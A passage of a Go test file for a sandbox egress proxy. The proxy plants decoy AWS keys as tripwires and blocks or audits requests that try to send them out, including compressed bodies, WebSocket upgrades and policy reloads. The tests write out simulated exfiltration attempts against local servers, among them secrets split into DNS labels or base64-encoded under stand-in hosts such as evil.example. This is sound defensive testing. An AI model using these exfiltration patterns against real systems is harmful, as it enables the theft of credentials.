	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(srv.Close)
	vals := armTestDecoys(t, srv)
	awsKey := vals["aws"][0]

	// 1. Decoy request on transparent port 80 is denied immediately without opening a hold or dialing upstream.
	cDecoy, sDecoy := net.Pipe()
	decoyDone := make(chan struct{})
	go func() {
		defer close(decoyDone)
		srv.HandleTransparent(context.Background(), sDecoy, "sts.amazonaws.com", 80)
	}()
	trDecoy := &http.Transport{
		DialContext: func(context.Context, string, string) (net.Conn, error) { return cDecoy, nil },
	}
	clDecoy := &http.Client{Transport: trDecoy, Timeout: 5 * time.Second}
	reqDecoy, _ := http.NewRequest(http.MethodPost, "http://sts.amazonaws.com/leak", strings.NewReader("key="+awsKey))
	respDecoy, err := clDecoy.Do(reqDecoy)
	if err != nil {
		t.Fatalf("transparent port 80 decoy request: %v", err)
	}
	_, _ = io.ReadAll(respDecoy.Body)
	_ = respDecoy.Body.Close()
	_ = cDecoy.Close()
	<-decoyDone

	if respDecoy.StatusCode != http.StatusForbidden {
		t.Fatalf("decoy port-80 status = %d, want 403", respDecoy.StatusCode)
	}
	if upstreamHits.Load() != 0 {
		t.Fatalf("upstreamHits after decoy = %d, want 0", upstreamHits.Load())
	}
	select {
	case id := <-holdIDs:
		t.Fatalf("decoy request unexpectedly opened hold %q", id)
	default:
	}

	// 2. Clean request on transparent port 80 opens a hold and, once approved, forwards over plain HTTP (not TLS).
	go func() {
		id := <-holdIDs
		_ = srv.Holds.AnswerOnce(id)
	}()

	cClean, sClean := net.Pipe()
	cleanDone := make(chan struct{})
	go func() {
		defer close(cleanDone)
		srv.HandleTransparent(context.Background(), sClean, "sts.amazonaws.com", 80)
	}()
	trClean := &http.Transport{
		DialContext: func(context.Context, string, string) (net.Conn, error) { return cClean, nil },
	}
	clClean := &http.Client{Transport: trClean, Timeout: 5 * time.Second}
	reqClean, _ := http.NewRequest(http.MethodGet, "http://sts.amazonaws.com/health", nil)
	respClean, err := clClean.Do(reqClean)
	if err != nil {
		t.Fatalf("transparent port 80 clean request: %v", err)
	}
	cleanBody, _ := io.ReadAll(respClean.Body)
	_ = respClean.Body.Close()
	_ = cClean.Close()
	<-cleanDone

	if respClean.StatusCode != http.StatusOK {
		t.Fatalf("clean port-80 status = %d (%q), want 200", respClean.StatusCode, string(cleanBody))
	}
	if string(cleanBody) != "plain-http-ok:/health" {
		t.Fatalf("clean port-80 body = %q, want %q", string(cleanBody), "plain-http-ok:/health")
	}
	if upstreamHits.Load() != 1 {
		t.Fatalf("upstreamHits = %d, want 1", upstreamHits.Load())
	}
	if sawTLS.Load() {
		t.Fatal("deferred port-80 forward unexpectedly spoke TLS")
	}
}

type failAfterReader struct {
	data []byte
	pos  int
	err  error
}

func (f *failAfterReader) Read(p []byte) (int, error) {
	if f.pos < len(f.data) {
		n := copy(p, f.data[f.pos:])
		f.pos += n
		return n, nil
	}
	return 0, f.err
}

func (f *failAfterReader) Close() error { return nil }

func TestDecoyBodyPeekErrorsFailClosedAndPreservePrefix(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "s-decoy-err",
		Sandbox: SandboxConfig{Preset: PresetBalanced},
		Network: NetworkConfig{Allow: []string{"example.com:80"}},
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	var (
		mu     sync.Mutex
		audits []AuditEvent
	)
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		Audit: func(ev AuditEvent) {
			mu.Lock()
			audits = append(audits, ev)
			mu.Unlock()
		},
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	t.Cleanup(srv.Close)
	vals := armTestDecoys(t, srv)
	awsKey := vals["aws"][0]
	readErr := errors.New("simulated body read failure")

	// 1. peekRequestBody must return partial bytes and restore them to r.Body even on error.
	reqPeek := httptest.NewRequest(http.MethodPost, "http://example.com/p", &failAfterReader{
		data: []byte("partial-prefix"),
		err:  readErr,
	})
	gotPrefix, err := peekRequestBody(reqPeek, DecoyBodyInspectBytes)
	if err == nil {
		t.Fatal("peekRequestBody returned nil error on failing body")
	}
	if string(gotPrefix) != "partial-prefix" {
		t.Fatalf("peekRequestBody partial prefix = %q, want %q", string(gotPrefix), "partial-prefix")
	}
	replayed, replayErr := io.ReadAll(reqPeek.Body)
	if !errors.Is(replayErr, readErr) {
		t.Fatalf("replayed body err = %v, want %v", replayErr, readErr)
	}
	if string(replayed) != "partial-prefix" {
		t.Fatalf("replayed body lost prefix: got %q, want %q", string(replayed), "partial-prefix")
	}

	// 2. Decoy in partial prefix before read error must still trigger 403 decoy audit.
	reqDecoy := httptest.NewRequest(http.MethodPost, "http://example.com/leak", &failAfterReader{
		data: []byte("token=" + awsKey),
		err:  readErr,
	})
	_, _, _, _, resp := srv.prepareHTTPRequest(reqDecoy)
	if resp != nil {
		defer func() { _ = resp.Body.Close() }()
	}
	if resp == nil || resp.StatusCode != http.StatusForbidden {
		status := 0
		if resp != nil {
			status = resp.StatusCode
		}
		t.Fatalf("prepareHTTPRequest with decoy in failing body status = %d, want 403", status)
	}
	mu.Lock()
	ev, ok := lastDecoyAudit(audits)
	mu.Unlock()
	if !ok || ev.Secret != "aws" {
		t.Fatalf("expected decoy audit for partial prefix match, got %+v", audits)
	}

	// 3. Clean partial prefix followed by read error must fail closed with 400 and Try: hint.
	reqFail := httptest.NewRequest(http.MethodPost, "http://example.com/clean", &failAfterReader{
		data: []byte("clean-prefix"),
		err:  readErr,
	})
	_, _, _, _, respFail := srv.prepareHTTPRequest(reqFail)
	if respFail == nil || respFail.StatusCode != http.StatusBadRequest {
		status := 0
		if respFail != nil {
			status = respFail.StatusCode
		}
		t.Fatalf("prepareHTTPRequest with failing clean body status = %d, want 400", status)
	}
	failBody, _ := io.ReadAll(respFail.Body)
	_ = respFail.Body.Close()
	if !strings.Contains(string(failBody), "Try:") {
		t.Fatalf("body peek failure response %q missing Try: hint", string(failBody))
	}
}

func TestDecoyCheckRequestMultiContentEncoding(t *testing.T) {
	reg := NewDecoyRegistry()
	defer reg.Close()
	secret := "AKIAIOSFODNN7DECOY99"
	reg.Register([]DecoyTripwire{{Name: "aws", Values: []string{secret}}})

	gzipBytes := func(in []byte) []byte {
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		_, _ = zw.Write(in)
		_ = zw.Close()
		return buf.Bytes()
	}
	deflateBytes := func(in []byte) []byte {
		var buf bytes.Buffer
		fw, err := flate.NewWriter(&buf, flate.DefaultCompression)
		if err != nil {
			t.Fatalf("flate.NewWriter: %v", err)
		}
		_, _ = fw.Write(in)
		_ = fw.Close()
		return buf.Bytes()
	}

	payload := []byte(strings.Repeat("telemetry-field=value&", 20) + "key=" + secret + "&" + strings.Repeat("more-context=12345&", 20))
	gzPayload := gzipBytes(payload)
	if bytes.Contains(gzPayload, []byte(secret)) {
		t.Fatal("gzip test payload unexpectedly contained raw secret bytes")
	}
	stackedPayload := gzipBytes(deflateBytes(payload))
	if bytes.Contains(stackedPayload, []byte(secret)) {
		t.Fatal("stacked test payload unexpectedly contained raw secret bytes")
	}

	t.Run("multiple Content-Encoding headers", func(t *testing.T) {
		r := httptest.NewRequest(http.MethodPost, "https://example.com/up", nil)
		r.Header.Add("Content-Encoding", "identity")
		r.Header.Add("Content-Encoding", "gzip")
		m, hit := reg.CheckRequest(r, gzPayload)
		if !hit || m.Name != "aws" {
			t.Fatalf("CheckRequest multi-header = (%+v, %v), want aws hit", m, hit)
		}
	})

	t.Run("comma-separated Content-Encoding", func(t *testing.T) {
		r := httptest.NewRequest(http.MethodPost, "https://example.com/up", nil)
		r.Header.Set("Content-Encoding", "identity, gzip")
		m, hit := reg.CheckRequest(r, gzPayload)
		if !hit || m.Name != "aws" {
			t.Fatalf("CheckRequest comma-separated = (%+v, %v), want aws hit", m, hit)
		}
	})

	t.Run("stacked deflate then gzip Content-Encoding", func(t *testing.T) {
		r := httptest.NewRequest(http.MethodPost, "https://example.com/up", nil)
		r.Header.Set("Content-Encoding", "deflate, gzip")
		m, hit := reg.CheckRequest(r, stackedPayload)
		if !hit || m.Name != "aws" {
			t.Fatalf("CheckRequest stacked = (%+v, %v), want aws hit", m, hit)
		}
	})
}

func TestDeferredDecoyWebSocketUpgradeAndKeepAliveEviction(t *testing.T) {
	askCfg := Config{
		Session: "s-decoy-ws",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{
			Unknown: UnknownAsk,
			Hold:    "5s",
		},
	}

	h := newInterceptHarness(t, askCfg, true)
	h.upstream.Config.Handler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/ws":
			hj, ok := w.(http.Hijacker)
			if !ok {
				http.Error(w, "no hijack", http.StatusInternalServerError)
				return
			}
			conn, rw, err := hj.Hijack()
			if err != nil {
				return
			}
			defer func() { _ = conn.Close() }()
			_, _ = rw.WriteString("HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n\r\n")
			_ = rw.Flush()
			_ = conn.SetDeadline(time.Now().Add(3 * time.Second))
			line, err := rw.ReadString('\n')
			if err != nil {
				return
			}
			_, _ = rw.WriteString("ok:" + line)
			_ = rw.Flush()
		default:
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, "pong")
		}
	})

	// Replace Holds with one carrying a HoldSink that approves sts.amazonaws.com on demand.
	holdIDs := make(chan string, 8)
	h.egressSrv.Holds.Close()
	h.egressSrv.Holds = NewHoldManager(h.engine, HoldOptions{
		OnChange: func(ev HoldStateEvent) {
			if ev.Opened && ev.OpenedHold != nil {
				select {
				case holdIDs <- ev.OpenedHold.ID:
				default:
				}
			}
		},
	})
	armTestDecoys(t, h.egressSrv)

	proxyAddr := h.proxySrv.Listener.Addr().String()

	t.Run("websocket upgrade enters passthrough on deferred-allowed decoy host", func(t *testing.T) {
		if err := h.egressSrv.ReloadPolicy(askCfg); err != nil {
			t.Fatalf("ReloadPolicy: %v", err)
		}
		go func() {
			id := <-holdIDs
			_ = h.egressSrv.Holds.AnswerOnce(id)
		}()

		conn := dialInterceptTLS(t, proxyAddr, "sts.amazonaws.com:443", "sts.amazonaws.com", h.egressSrv.CA.CertPool(), []string{"http/1.1"})
		defer func() { _ = conn.Close() }()
		_ = conn.SetDeadline(time.Now().Add(3 * time.Second))
		_, err := io.WriteString(conn, "GET /ws HTTP/1.1\r\nHost: sts.amazonaws.com\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n")
		if err != nil {
			t.Fatalf("write ws upgrade: %v", err)
		}
		br := bufio.NewReader(conn)
		statusLine, err := br.ReadString('\n')
		if err != nil || !strings.Contains(statusLine, "101") {
			t.Fatalf("ws status = %q err=%v, want 101", statusLine, err)
		}
		for {
			line, err := br.ReadString('\n')
			if err != nil {
				t.Fatalf("ws header: %v", err)
			}
			if line == "\r\n" {
				break
			}
		}
		// Non-HTTP frame payload must pass through raw without HTTP/1 head validation rejecting it.
		if _, err := io.WriteString(conn, "raw-ws-frame\n"); err != nil {
			t.Fatalf("write ws payload: %v", err)
		}
		reply, err := br.ReadString('\n')
		if err != nil || reply != "ok:raw-ws-frame\n" {
			t.Fatalf("ws reply = %q err=%v, want %q", reply, err, "ok:raw-ws-frame\n")
		}
	})

	t.Run("idle keep-alive deferred-decoy connection closes on policy reload", func(t *testing.T) {
		if err := h.egressSrv.ReloadPolicy(askCfg); err != nil {
			t.Fatalf("ReloadPolicy: %v", err)
		}
		go func() {
			id := <-holdIDs
			_ = h.egressSrv.Holds.AnswerSession(id)
		}()

		conn := dialInterceptTLS(t, proxyAddr, "sts.amazonaws.com:443", "sts.amazonaws.com", h.egressSrv.CA.CertPool(), []string{"http/1.1"})
		defer func() { _ = conn.Close() }()
		_ = conn.SetDeadline(time.Now().Add(3 * time.Second))
		if _, err := io.WriteString(conn, "GET /ping HTTP/1.1\r\nHost: sts.amazonaws.com\r\n\r\n"); err != nil {
			t.Fatalf("write /ping: %v", err)
		}
		br := bufio.NewReader(conn)
		resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodGet})
		if err != nil {
			t.Fatalf("read /ping: %v", err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusOK || string(body) != "pong" {
			t.Fatalf("/ping = %d %q, want 200 pong", resp.StatusCode, string(body))
		}

		// Now deny sts.amazonaws.com; the idle keep-alive connection must close promptly.
		if err := h.egressSrv.ReloadPolicy(Config{
			Session: "s-decoy-ws",
			Sandbox: SandboxConfig{Preset: PresetLocked},
			Network: NetworkConfig{
				Deny:    []string{"sts.amazonaws.com"},
				Unknown: UnknownDeny,
			},
		}); err != nil {
			t.Fatalf("ReloadPolicy deny: %v", err)
		}
		_ = conn.SetReadDeadline(time.Now().Add(1500 * time.Millisecond))
		_, err = br.ReadByte()
		if err == nil {
			t.Fatal("idle deferred-decoy keep-alive connection stayed open after ReloadPolicy")
		}
		var ne net.Error
		if errors.As(err, &ne) && ne.Timeout() {
			t.Fatal("idle deferred-decoy keep-alive connection timed out instead of being evicted")
		}
	})
}

func TestTransparentDecoyHoldClientGoneAudit(t *testing.T) {
	eng, err := NewEngine(Config{
		Session: "s-decoy-gone",
		Sandbox: SandboxConfig{Preset: PresetLocked},
		Network: NetworkConfig{Unknown: UnknownAsk, Hold: "5s"},
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	holdOpened := make(chan struct{}, 2)
	var (
		mu     sync.Mutex
		audits []AuditEvent
	)
	srv, err := NewServer(ServerOptions{
		Engine: eng,
		HoldSink: func(ev HoldStateEvent) {
			if ev.Opened && ev.OpenedHold != nil {
				select {
				case holdOpened <- struct{}{}:
				default:
				}
			}
		},
		Audit: func(ev AuditEvent) {
			mu.Lock()
			audits = append(audits, ev)
			mu.Unlock()
		},
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}
	t.Cleanup(srv.Close)
	armTestDecoys(t, srv)

	ctx, cancel := context.WithCancel(context.Background())
	client, server := net.Pipe()
	done := make(chan struct{})
	go func() {
		defer close(done)
		srv.HandleTransparent(ctx, server, "sts.amazonaws.com", 80)
	}()

	_ = client.SetWriteDeadline(time.Now().Add(2 * time.Second))
	if _, err := io.WriteString(client, "GET /hold HTTP/1.1\r\nHost: sts.amazonaws.com\r\n\r\n"); err != nil {
		t.Fatalf("write request: %v", err)
	}
	select {
	case <-holdOpened:
	case <-time.After(2 * time.Second):
		t.Fatal("hold did not open")
	}
	cancel()
	_ = client.Close()

	select {
	case <-done:
	case <-time.After(2 * time.Second):
		t.Fatal("HandleTransparent did not exit after client disconnect")
	}

	mu.Lock()
	defer mu.Unlock()
	for _, ev := range audits {
		if ev.Rule == "unknown:ask" && ev.Decision == "hold" {
			if ev.Status != 0 || ev.Why != "client disconnected during hold" {
				t.Fatalf("HoldClientGone audit = {Status:%d Why:%q}, want Status:0 Why:%q", ev.Status, ev.Why, "client disconnected during hold")
			}
			return
		}
	}
	t.Fatalf("missing unknown:ask hold audit event; got %+v", audits)
}

// Regression tests for T0656 #2, #3 and R2-7a-codex #2, #9.
func TestDecoyRedactSplitCheckRequestHostAndZlibDeflate(t *testing.T) {
	reg := NewDecoyRegistry()
	defer reg.Close()
	rawKey := "AKIA1234567890ABCDEF"
	reg.Register([]DecoyTripwire{{Name: "aws", Values: []string{rawKey}}})

	// T0656 #2: RedactHost must redact dot-split raw and base64 decoys,
	// including with multi-byte Unicode prefixes.
	splitRaw := "İ.akia1234.567890abcdef.evil.example"
	if got := reg.RedactHost(splitRaw); got != "İ.[DECOY_AWS].evil.example" {
		t.Fatalf("RedactHost(dot-split raw) = %q, want %q", got, "İ.[DECOY_AWS].evil.example")
	}
	b64 := strings.ToLower(base64.RawURLEncoding.EncodeToString([]byte(rawKey)))
	splitB64 := b64[:12] + "." + b64[12:] + ".evil.example"
	if _, ok := reg.CheckDNS(splitB64); !ok {
		t.Fatalf("CheckDNS missed dot-split base64 decoy %q", splitB64)
	}
	if got := reg.RedactHost(splitB64); got != "[DECOY_AWS].evil.example" {
		t.Fatalf("RedactHost(dot-split base64) = %q, want %q", got, "[DECOY_AWS].evil.example")
	}

	// T0656 #3: CheckRequest must catch lowercased and dot-split hostnames.
	for _, rawURL := range []string{
		"http://" + strings.ToLower(rawKey) + ".evil.example:80/ping",
		"http://akia1234.567890abcdef.evil.example/ping",
		"http://" + splitB64 + "/ping",
	} {
		req, err := http.NewRequest(http.MethodGet, rawURL, nil)
		if err != nil {
			t.Fatalf("NewRequest(%q): %v", rawURL, err)
		}
		if m, ok := reg.CheckRequest(req, nil); !ok || m.Name != "aws" {
			t.Fatalf("CheckRequest(%q) = (%+v, %v), want aws match", rawURL, m, ok)
		}
	}

	// R2-7a-codex #2: RFC 1950 zlib-wrapped Content-Encoding: deflate.
	var zbuf bytes.Buffer
	zw := zlib.NewWriter(&zbuf)
	payload := strings.Repeat("padding-for-huffman-coding-", 20) + "secret=" + rawKey
	_, _ = zw.Write([]byte(payload))
	_ = zw.Close()
	if bytes.Contains(zbuf.Bytes(), []byte(rawKey)) {
		t.Fatal("test setup: zlib output unexpectedly contained raw decoy bytes")
	}
	req, _ := http.NewRequest(http.MethodPost, "https://api.example/upload", nil)
	req.Header.Set("Content-Encoding", "deflate")
	if m, ok := reg.CheckRequest(req, zbuf.Bytes()); !ok || m.Name != "aws" {
		t.Fatalf("CheckRequest(zlib deflate) = (%+v, %v), want aws match", m, ok)
	}
}

type countingDecoyJudge struct {
	calls atomic.Int32
	fn    func(context.Context, classify.JudgeRequest) (classify.JudgeAnswer, error)
}

func (j *countingDecoyJudge) Judge(ctx context.Context, req classify.JudgeRequest) (classify.JudgeAnswer, error) {
	j.calls.Add(1)
	return j.fn(ctx, req)
}

// Regression test for T0656 #6: serveDeniedDecoyHTTP re-evaluates live policy
// on keep-alive connections (so session grants and live policy deny apply
// per-request without re-classifying) and preserves transparent wait caps.
func TestServeDeniedDecoyHTTPKeepAliveAndTransparentClassify(t *testing.T) {
	t.Run("keep-alive reuses session grant and honors live deny", func(t *testing.T) {
		up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			_, _ = w.Write([]byte("ok:" + r.URL.Path))
		}))
		defer up.Close()
		upAddr := strings.TrimPrefix(up.URL, "http://")

		rdapOff := false
		eng, err := NewEngine(Config{
			Session: "s-decoy-ka",
			Sandbox: SandboxConfig{Preset: PresetLocked},
			Network: NetworkConfig{Unknown: UnknownClassify},
			Classifier: api.ClassifierConfig{
				Judge: api.ClassifierJudgeCommand, Command: "true",
				MaxScope: api.ClassifierScopeSession, Unsure: api.ClassifierUnsureDeny,
				RDAP: &rdapOff,
			},
		})
		if err != nil {
			t.Fatalf("NewEngine: %v", err)
		}
		ap, err := NewAddressPolicyWithHosts(nil)
		if err != nil {
			t.Fatalf("NewAddressPolicyWithHosts: %v", err)
		}
		sd := &SafeDialer{
			Addrs:    ap,
			Resolver: staticTestResolver{netip.MustParseAddr("93.184.216.34")},
			Dial: func(ctx context.Context, network, _ string) (net.Conn, error) {
				return (&net.Dialer{}).DialContext(ctx, network, upAddr)
			},
		}
		judge := &countingDecoyJudge{
			fn: func(context.Context, classify.JudgeRequest) (classify.JudgeAnswer, error) {
				return classify.JudgeAnswer{
					Decision: classify.DecisionAllow,
					Scope:    api.ClassifierScopeSession,
					Reason:   "test allow",
				}, nil
			},
		}
		srv, err := NewServer(ServerOptions{
			Engine: eng,
			Addrs:  ap,
			Dialer: sd,
			Judge:  judge,
		})
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		t.Cleanup(srv.Close)
		srv.Decoys.Register([]DecoyTripwire{{Name: "aws", Values: []string{"AKIA1234567890ABCDEF"}, Hosts: []string{"sts.amazonaws.com"}}})
		eng.RegisterDecoyHosts(srv.Decoys.Hosts())

		client, server := net.Pipe()
		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.HandleTransparent(context.Background(), server, "sts.amazonaws.com", 80)
		}()
		defer func() {
			_ = client.Close()
			<-done
		}()

		br := bufio.NewReader(client)
		send := func(path string) int {
			_ = client.SetDeadline(time.Now().Add(3 * time.Second))
			if _, err := io.WriteString(client, "GET "+path+" HTTP/1.1\r\nHost: sts.amazonaws.com\r\n\r\n"); err != nil {
				t.Fatalf("write %s: %v", path, err)
			}
			resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodGet})
			if err != nil {
				t.Fatalf("read %s: %v", path, err)
			}
			_, _ = io.Copy(io.Discard, resp.Body)
			_ = resp.Body.Close()
			return resp.StatusCode
		}

		// Request 1 triggers classifier once and installs a session grant.
		if st := send("/first"); st != http.StatusOK {
			t.Fatalf("first status = %d, want 200", st)
		}
		if got := judge.calls.Load(); got != 1 {
			t.Fatalf("judge calls after 1st req = %d, want 1", got)
		}
		// Request 2 on the same keep-alive connection uses the session grant.
		if st := send("/second"); st != http.StatusOK {
			t.Fatalf("second status = %d, want 200", st)
		}
		if got := judge.calls.Load(); got != 1 {
			t.Fatalf("judge calls after 2nd req = %d, want 1 (must not re-classify)", got)
		}
		// Live deny stops Request 3 on the same connection without re-classifying.
		if err := eng.Deny("sts.amazonaws.com:80"); err != nil {
			t.Fatalf("Deny: %v", err)
		}
		if st := send("/third"); st != http.StatusForbidden {
			t.Fatalf("third status after live deny = %d, want 403", st)
		}
		if got := judge.calls.Load(); got != 1 {
			t.Fatalf("judge calls after live deny = %d, want 1", got)
		}
	})

	t.Run("transparent decoy classify honors transparent wait cap", func(t *testing.T) {
		rdapOff := false
		eng, err := NewEngine(Config{
			Session: "s-decoy-trans-cap",
			Sandbox: SandboxConfig{Preset: PresetLocked},
			Network: NetworkConfig{Unknown: UnknownClassify, Hold: "5s", AskOpen: "5m"},
			Classifier: api.ClassifierConfig{
				Judge: api.ClassifierJudgeCommand, Command: "true",
				MaxScope: api.ClassifierScopeOnce, Unsure: api.ClassifierUnsureAsk,
				RDAP: &rdapOff,
			},
		})
		if err != nil {
			t.Fatalf("NewEngine: %v", err)
		}
		judgeRelease := make(chan struct{})
		defer close(judgeRelease)
		judge := &countingDecoyJudge{
			fn: func(ctx context.Context, _ classify.JudgeRequest) (classify.JudgeAnswer, error) {
				select {
				case <-judgeRelease:
				case <-ctx.Done():
					return classify.JudgeAnswer{}, ctx.Err()
				}
				return classify.JudgeAnswer{Decision: classify.DecisionUnsure}, nil
			},
		}
		srv, err := NewServer(ServerOptions{
			Engine:               eng,
			Judge:                judge,
			TransparentJudgeWait: 60 * time.Millisecond,
		})
		if err != nil {
			t.Fatalf("NewServer: %v", err)
		}
		t.Cleanup(srv.Close)
		srv.Decoys.Register([]DecoyTripwire{{Name: "aws", Values: []string{"AKIA1234567890ABCDEF"}, Hosts: []string{"sts.amazonaws.com"}}})
		eng.RegisterDecoyHosts(srv.Decoys.Hosts())

		client, server := net.Pipe()
		done := make(chan struct{})
		go func() {
			defer close(done)
			srv.HandleTransparent(context.Background(), server, "sts.amazonaws.com", 80)
		}()
		defer func() {
			_ = client.Close()
			<-done
		}()

		start := time.Now()
		_ = client.SetDeadline(time.Now().Add(3 * time.Second))
		if _, err := io.WriteString(client, "GET /slow HTTP/1.1\r\nHost: sts.amazonaws.com\r\nConnection: close\r\n\r\n"); err != nil {
			t.Fatalf("write: %v", err)
		}
		resp, err := http.ReadResponse(bufio.NewReader(client), &http.Request{Method: http.MethodGet})
		if err != nil {
			t.Fatalf("read: %v", err)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		_ = resp.Body.Close()
		elapsed := time.Since(start)
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("status = %d, want 403", resp.StatusCode)
		}
		if elapsed > time.Second {
			t.Fatalf("transparent decoy classify took %v, expected <= 1s (60ms transparent wait cap)", elapsed)
		}
		if snap := srv.Holds.Snapshot(); len(snap.Held) != 1 || snap.Held[0].Host != "sts.amazonaws.com" {
			t.Fatalf("expected 1 open hold for sts.amazonaws.com after transparent wait cap, got %+v", snap.Held)
		}
	})
}
